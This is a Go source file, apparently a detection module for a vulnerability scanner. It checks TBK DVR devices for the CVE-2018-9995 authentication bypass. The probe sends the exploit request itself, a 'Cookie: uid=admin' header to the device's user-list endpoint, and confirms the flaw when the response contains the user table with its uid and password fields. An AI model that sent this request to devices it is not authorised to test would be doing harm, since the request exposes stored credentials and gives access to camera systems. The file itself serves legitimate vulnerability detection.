package modules

import "encoding/json"

const cve20189995ID = "CVE-2018-9995"

type cve20189995 struct{}

func init() { Register(&cve20189995{}) }

func (m *cve20189995) ID() string       { return cve20189995ID }
func (m *cve20189995) Vendor() string   { return "dvr" }
func (m *cve20189995) Severity() string { return "critical" }
func (m *cve20189995) Description() string {
	return "TBK DVR4104/DVR4216 authentication bypass — Cookie: uid=admin grants unauthenticated access to the device user table"
}

func (m *cve20189995) Detect(ctx *ScanContext) *Match {
	if !ctx.HasBrand("dvr") {
		return nil
	}
	if ev := m.probeDeviceRsp(ctx); ev != "" {
		return &Match{CVE: m.ID(), Severity: m.Severity(), Confidence: "high", Evidence: ev}
	}
	return nil
}

func (m *cve20189995) probeDeviceRsp(ctx *ScanContext) string {
	headers := map[string]string{"Cookie": "uid=admin", "Accept": "*/*"}
	resp, body, err := ctx.GetWithHeaders("/device.rsp?opt=user&cmd=list", headers)
	if err != nil || resp.StatusCode != 200 {
		return ""
	}
	if !looksLikeDVRCredentialList(body) {
		return ""
	}
	return "/device.rsp?opt=user&cmd=list returned the DVR user table without authentication"
}

func looksLikeDVRCredentialList(body []byte) bool {
	var env struct {
		Result int               `json:"result"`
		List   []json.RawMessage `json:"list"`
	}
	if err := json.Unmarshal(body, &env); err != nil {
		return false
	}
	if len(env.List) == 0 {
		return false
	}
	for _, raw := range env.List {
		var user struct {
			UID      string `json:"uid"`
			Pwd      string `json:"pwd"`
			Playback *int64 `json:"playback"`
			View     *int64 `json:"view"`
		}
		if err := json.Unmarshal(raw, &user); err != nil {
			continue
		}
		if user.UID != "" && user.Playback != nil && user.View != nil {
			return true
		}
	}
	return false
}
